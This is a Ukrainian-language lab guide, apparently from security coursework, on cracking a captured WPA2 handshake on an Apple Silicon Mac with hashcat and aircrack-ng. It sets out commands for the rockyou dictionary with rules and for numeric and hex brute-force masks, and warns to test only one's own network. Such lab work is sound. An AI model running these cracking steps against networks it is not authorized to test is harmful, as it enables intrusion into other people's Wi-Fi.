# 🍎 Крекінг WPA2-handshake на macOS (Apple Silicon, M3)

Практичне доповнення до [основної лаби](../wifi.md): як **відновити пароль із уже
захопленого handshake** на MacBook з чипом Apple Silicon. Захоплення (`airodump-ng`,
monitor mode, injection) на macOS не працює — для цього потрібен Kali + USB-адаптер.
А ось **офлайн-перебір** готового `.cap`/`.pcap` виконується на Mac нативно, і навіть
швидше за Kali у віртуалці, бо hashcat задіює **GPU M3 через Metal** (у VM GPU немає).

> ⚠️ **Застереження.** Виконувати лише для **власної** мережі або з письмовим дозволом
> власника. Перебір чужого WiFi незаконний.

---

## 📦 Що встановити на Mac

Через [Homebrew](https://brew.sh):

```sh
brew install hashcat hcxtools aircrack-ng
```

| Пакет | Навіщо |
|-------|--------|
| `hashcat` | основний крекер; на M3 рахує на GPU (backend Metal) |
| `hcxtools` | конвертація `.pcap` → формат hashcat (`.hc22000`) |
| `aircrack-ng` | простий CPU-варіант і перевірка наявності handshake |

Переконатися, що hashcat бачить GPU:

```sh
hashcat -I          # у списку має бути Apple M3 GPU (Metal)
```

---

## 📚 Словник (rockyou)

```sh
# завантажити
curl -L -o ~/rockyou.txt \
  https://github.com/danielmiessler/SecLists/raw/master/Passwords/Leaked-Databases/rockyou.txt

# відфільтрувати ≥8 символів (WPA2 коротших не має → перебір швидший)
awk 'length($0)>=8' ~/rockyou.txt > ~/rockyou_wpa.txt
```

---

## 📥 Перенести handshake на Mac

Файл крихітний (кілька КБ). Будь-який спосіб: `scp` з Kali, Shared Folder VirtualBox,
флешка, хмара.

```sh
# приклад через scp (на Kali має бути увімкнений SSH)
scp volodymyr@<kali-ip>:~/Desktop/HS_*.pcap ~/
```

Перевірити, що handshake справді в файлі:

```sh
aircrack-ng ~/HS_<BSSID>_<SSID>.pcap
# має показати мережу з позначкою "1 handshake"
```

---

## 🎯 Методологія крекінгу «наосліп» (як атакуючий, що не знає пароля)

Саме цей порядок використовують на практиці. Кожен крок — логічне припущення, а не
знання конкретного пароля.

```sh
# конвертувати один раз
hcxpcapngtool -o hs.hc22000 ~/HS_<BSSID>_<SSID>.pcap
```

### Етап 1. Словник + правила (людські паролі)

```sh
hashcat -m 22000 hs.hc22000 ~/rockyou_wpa.txt \
        -r $(brew --prefix)/share/hashcat/rules/best64.rule
```

Ловить `password1`, `qwerty123`, імена+роки тощо. Якщо пароль не «людський» —
отримаємо `Exhausted`, і це нормальний, задокументований результат.

### Етап 2. Цифрові маски (роутери часто мають цифрові заводські паролі)

```sh
hashcat -m 22000 hs.hc22000 -a 3 '?d?d?d?d?d?d?d?d'          # 8 цифр
hashcat -m 22000 hs.hc22000 -a 3 '?d?d?d?d?d?d?d?d?d'        # 9 цифр
hashcat -m 22000 hs.hc22000 -a 3 '?d?d?d?d?d?d?d?d?d?d'      # 10 цифр
```

`?d` — одна цифра (0–9). Маска `?d×8` перебирає **всі** 10⁸ = 100 млн комбінацій,
тож будь-який 8-значний цифровий пароль гарантовано знайдеться.

### Етап 3. Резерв: змішані маски / великі словники

```sh
hashcat -m 22000 hs.hc22000 -a 3 '?h?h?h?h?h?h?h?h'   # hex-дефолти
hashcat -m 22000 hs.hc22000 ~/weakpass_4.txt          # великий словник (weakpass.com)
```

### Подивитися знайдений пароль

```sh
hashcat -m 22000 hs.hc22000 --show
```

---

## 🧭 Порядок коротко

```
1. rockyou_wpa + best64.rule   → людські паролі
2. маска ?d×8 (далі ?d×9, ?d×10) → цифрові дефолти роутерів
3. змішані маски / weakpass      → резерв
```

## 🐢 Простий варіант без hashcat (CPU, aircrack-ng)

```sh
aircrack-ng -w ~/rockyou_wpa.txt ~/HS_<BSSID>_<SSID>.pcap
```

Повільніше (тільки CPU, без масок), але для невеликого словника достатньо.

---

## ⚠️ Висновок

- **Захоплення** на macOS не зробити — лише **крекінг готового файлу**.
- GPU M3 (Metal) робить офлайн-перебір помітно швидшим за Kali-VM.
- **Числовий пароль слабкий**: простір 10⁸ (8 цифр) перебирається за хвилини на GPU.
  Надійний пароль — довгий, з літерами, цифрами й символами, не зі словника.
